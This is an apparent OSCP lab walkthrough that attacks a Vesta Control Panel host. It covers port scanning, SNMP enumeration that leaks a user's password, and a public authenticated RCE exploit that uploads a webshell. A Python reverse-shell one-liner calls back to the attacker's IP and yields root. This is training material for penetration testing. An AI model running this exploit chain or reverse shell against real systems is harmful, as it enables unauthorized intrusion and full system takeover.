## Initial Foothold

Port scan `192.168.139.156`
```
21/tcp   open  ftp        vsftpd 3.0.3
| ssl-cert: Subject: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
| Issuer: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
22/tcp   open  ssh        OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
25/tcp   open  smtp       Exim smtpd 4.90_1
| smtp-commands: lab-pwk2-student-cl6-156-ubuntu20-frankfurt-247-089 Hello nmap.scanme.org [192.168.45.167], SIZE 52428800, 8BITMIME, PIPELINING, AUTH PLAIN LOGIN, CHUNKING, STARTTLS, HELP
|_ Commands supported: AUTH STARTTLS HELO EHLO MAIL RCPT DATA BDAT NOOP QUIT RSET HELP
53/tcp   open  domain     ISC BIND 9.11.3-1ubuntu1.18 (Ubuntu Linux)
80/tcp   open  http       nginx
|_http-title: oscp.exam &mdash; Coming Soon
| http-methods: 
|   Supported Methods: HEAD GET POST OPTIONS TRACE
|_  Potentially risky methods: TRACE
110/tcp  open  pop3       Dovecot pop3d
| ssl-cert: Subject: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
| Issuer: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
|_pop3-capabilities: USER AUTH-RESP-CODE SASL(PLAIN LOGIN) RESP-CODES UIDL TOP PIPELINING STLS CAPA
143/tcp  open  imap       Dovecot imapd (Ubuntu)
|_imap-capabilities: IDLE STARTTLS ID LITERAL+ IMAP4rev1 SASL-IR AUTH=LOGINA0001 capabilities OK AUTH=PLAIN post-login listed have Pre-login LOGIN-REFERRALS more 
465/tcp  open  ssl/smtps?
| ssl-cert: Subject: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
| Issuer: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
|_ Commands supported: AUTH HELO EHLO MAIL RCPT DATA BDAT NOOP QUIT RSET HELP
587/tcp  open  smtp       Exim smtpd 4.90_1
| smtp-commands: lab-pwk2-student-cl6-156-ubuntu20-frankfurt-247-089 Hello nmap.scanme.org [192.168.45.167], SIZE 52428800, 8BITMIME, PIPELINING, AUTH PLAIN LOGIN, CHUNKING, STARTTLS, HELP
993/tcp  open  ssl/imaps?
|_ssl-date: TLS randomness does not represent time
|_imap-capabilities: capabilities IDLE more AUTH=PLAIN Pre-login listed ID LITERAL+ post-login IMAP4rev1 have SASL-IR ENABLE LOGIN-REFERRALS AUTH=LOGINA0001 OK
| ssl-cert: Subject: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
| Issuer: commonName=oscp.example.com/organizationName=Vesta Control 
995/tcp  open  ssl/pop3s?
|_pop3-capabilities: RESP-CODES AUTH-RESP-CODE TOP UIDL USER SASL(PLAIN LOGIN) PIPELINING CAPA
| ssl-cert: Subject: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
| Issuer: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
2525/tcp open  smtp       Exim smtpd 4.90_1
| ssl-cert: Subject: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
| Issuer: commonName=oscp.example.com/organizationName=Vesta Control Panel/stateOrProvinceName=California/countryName=US
3306/tcp open  mysql      MySQL 5.7.40-0ubuntu0.18.04.1
| ssl-cert: Subject: commonName=MySQL_Server_5.7.40_Auto_Generated_Server_Certificate
| Issuer: commonName=MySQL_Server_5.7.40_Auto_Generated_CA_Certificate
| mysql-info: 
|   Protocol: 10
|   Version: 5.7.40-0ubuntu0.18.04.1
|   Thread ID: 10
|   Capabilities flags: 65535
|   Some Capabilities: Speaks41ProtocolNew, Support41Auth, LongColumnFlag, SupportsTransactions, LongPassword, IgnoreSigpipes, SwitchToSSLAfterHandshake, SupportsLoadDataLocal, ODBCClient, SupportsCompression, IgnoreSpaceBeforeParenthesis, FoundRows, InteractiveClient, DontAllowDatabaseTableColumn, ConnectWithDatabase, Speaks41ProtocolOld, SupportsMultipleResults, SupportsMultipleStatments, SupportsAuthPlugins
|   Status: Autocommit
|   Salt: \x1Du
| LA^NM\/%N\x0C\x12.J\x0D?\x04_
|_  Auth Plugin Name: mysql_native_password
8080/tcp open  http       Apache httpd 2.4.29 ((Ubuntu) mod_fcgid/2.3.9 OpenSSL/1.1.1)
|_http-open-proxy: Proxy might be redirecting requests
|_http-server-header: Apache/2.4.29 (Ubuntu) mod_fcgid/2.3.9 OpenSSL/1.1.1
| http-methods: 
|   Supported Methods: HEAD GET POST OPTIONS TRACE
|_  Potentially risky methods: TRACE
|_http-title: oscp.exam &mdash; Coming Soon
8083/tcp open  http       nginx
|_http-title: Did not follow redirect to https://192.168.139.156:8083/
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
8443/tcp open  http       Apache httpd 2.4.29 ((Ubuntu) mod_fcgid/2.3.9 OpenSSL/1.1.1)
|_http-title: Apache2 Ubuntu Default Page: It works
| http-methods: 
|   Supported Methods: HEAD GET POST OPTIONS TRACE
|_  Potentially risky methods: TRACE
|_http-server-header: Apache/2.4.29 (Ubuntu) mod_fcgid/2.3.9 OpenSSL/1.1.1
Service Info: Host: lab-pwk2-student-cl6-156-ubuntu20-frankfurt-247-089; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

PORT    STATE SERVICE VERSION
53/udp  open  domain  ISC BIND 9.11.3-1ubuntu1.18 (Ubuntu Linux)
| dns-nsid: 
|_  bind.version: 9.11.3-1ubuntu1.18-Ubuntu
161/udp open  snmp    SNMPv1 server; net-snmp SNMPv3 server (public)
| snmp-info: 
|   enterprise: net-snmp
|   engineIDFormat: unknown
|   engineIDData: 93840921de106a6300000000
|   snmpEngineBoots: 14
|_  snmpEngineTime: 1h22m10s
| snmp-processes: 
```
Ports
- 21 - no anonymous ftp
- 25, 587, 2525 (smtp) - try to enumerate users
```
┌──(kali㉿kali)-[~]
└─$ smtp-user-enum -M VRFY -U /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt -t 192.168.139.156 
```
- 3306 (mysql) - cant login anonymously
```
┌──(kali㉿kali)-[~]
└─$ mysql -u root -p -h 192.168.139.156 --skip-ssl
Enter password: 
ERROR 1045 (28000): Access denied for user 'root'@'192.168.45.167' (using password: NO)
```
- 80 (web) - oscp.exam, server control panel by vesta. /webmail and /phpmyadmin. Default creds do not work. webmail is ran on roundcube.
- 8080 (web) - clone of 80.
- 8083 (web) - vesta login page. Tried default creds and did not work.
- 161 (snmp) - check community and check extend objects
```
┌──(kali㉿kali)-[~]
└─$ onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp-onesixtyone.txt 192.168.139.156
Scanning 1 hosts, 3218 communities
192.168.139.156 [public] Linux lab-pwk2-student-cl6-156-ubuntu20-frankfurt-247-089 4.15.0-20-generic #21-Ubuntu SMP Tue Apr 24 06:16:15 UTC 2018 x86_64
192.168.139.156 [public] Linux lab-pwk2-student-cl6-156-ubuntu20-frankfurt-247-089 4.15.0-20-generic #21-Ubuntu SMP Tue Apr 24 06:16:15 UTC 2018 x86_64

┌──(kali㉿kali)-[~]
└─$ snmpwalk -v2c -c public 192.168.139.156 NET-SNMP-EXTEND-MIB::nsExtendObjects

NET-SNMP-EXTEND-MIB::nsExtendNumEntries.0 = INTEGER: 2
NET-SNMP-EXTEND-MIB::nsExtendCommand."reset-password" = STRING: /bin/sh
NET-SNMP-EXTEND-MIB::nsExtendCommand."reset-password-cmd" = STRING: /bin/echo
NET-SNMP-EXTEND-MIB::nsExtendArgs."reset-password" = STRING: -c "echo \"jack:3PUKsX98BMupBiCf\" | chpasswd"
NET-SNMP-EXTEND-MIB::nsExtendArgs."reset-password-cmd" = STRING: "\"jack:3PUKsX98BMupBiCf\" | chpasswd"
NET-SNMP-EXTEND-MIB::nsExtendInput."reset-password" = STRING: 
NET-SNMP-EXTEND-MIB::nsExtendInput."reset-password-cmd" = STRING: 
NET-SNMP-EXTEND-MIB::nsExtendCacheTime."reset-password" = INTEGER: 5
NET-SNMP-EXTEND-MIB::nsExtendCacheTime."reset-password-cmd" = INTEGER: 5
NET-SNMP-EXTEND-MIB::nsExtendExecType."reset-password" = INTEGER: shell(2)
NET-SNMP-EXTEND-MIB::nsExtendExecType."reset-password-cmd" = INTEGER: shell(2)
NET-SNMP-EXTEND-MIB::nsExtendRunType."reset-password" = INTEGER: run-on-read(1)
NET-SNMP-EXTEND-MIB::nsExtendRunType."reset-password-cmd" = INTEGER: run-on-read(1)
NET-SNMP-EXTEND-MIB::nsExtendStorage."reset-password" = INTEGER: permanent(4)
NET-SNMP-EXTEND-MIB::nsExtendStorage."reset-password-cmd" = INTEGER: permanent(4)
NET-SNMP-EXTEND-MIB::nsExtendStatus."reset-password" = INTEGER: active(1)
NET-SNMP-EXTEND-MIB::nsExtendStatus."reset-password-cmd" = INTEGER: active(1)
NET-SNMP-EXTEND-MIB::nsExtendOutput1Line."reset-password" = STRING: Changing password for jack.
NET-SNMP-EXTEND-MIB::nsExtendOutput1Line."reset-password-cmd" = STRING: "jack:3PUKsX98BMupBiCf" | chpasswd
NET-SNMP-EXTEND-MIB::nsExtendOutputFull."reset-password" = STRING: Changing password for jack.
NET-SNMP-EXTEND-MIB::nsExtendOutputFull."reset-password-cmd" = STRING: "jack:3PUKsX98BMupBiCf" | chpasswd
NET-SNMP-EXTEND-MIB::nsExtendOutNumLines."reset-password" = INTEGER: 1
NET-SNMP-EXTEND-MIB::nsExtendOutNumLines."reset-password-cmd" = INTEGER: 1
NET-SNMP-EXTEND-MIB::nsExtendResult."reset-password" = INTEGER: 256
NET-SNMP-EXTEND-MIB::nsExtendResult."reset-password-cmd" = INTEGER: 0
NET-SNMP-EXTEND-MIB::nsExtendOutLine."reset-password".1 = STRING: Changing password for jack.
NET-SNMP-EXTEND-MIB::nsExtendOutLine."reset-password-cmd".1 = STRING: "jack:3PUKsX98BMupBiCf" | chpasswd

```

We obtain `jack:3PUKsX98BMupBiCf`.

Use an authenticated RCE exploit on vesta that we found on google: https://github.com/CSpanias/vesta-rce-exploit
```
┌──(kali㉿kali)-[~/…/challengelab/OSCPC/frankfurt/vesta-rce-exploit]
└─$ python3 vesta-rce-exploit.py https://192.168.139.156:8083 jack '3PUKsX98BMupBiCf'
[INFO] Attempting login to https://192.168.139.156:8083 as jack
[+] Logged in as jack
[INFO] Checking for existing webshell or creating one
[!] 2ssg6xrrqj.poc not found, creating one...
[+] 2ssg6xrrqj.poc added
[+] 2ssg6xrrqj.poc found, looking up webshell
[!] webshell not found, creating one..
[+] Webshell uploaded
[INFO] Creating mailbox on domain 2ssg6xrrqj.poc
[!] Mail domain not found, creating one..
[+] Mail domain created
[+] Mail account created
[INFO] Editing mailbox to test payload
[INFO] Deploying backdoor via mailbox editing
[INFO] [+] Root shell possibly obtained. Enter commands:
# python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("192.168.45.167",8443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/sh")'
```

Caught a reverse shell on port 8443 and it has root privileges
```
┌──(kali㉿kali)-[~]
└─$ nc -nvlp  8443               
listening on [any] 8443 ...
connect to [192.168.45.167] from (UNKNOWN) [192.168.139.156] 39558
# whoami
whoami
root
```
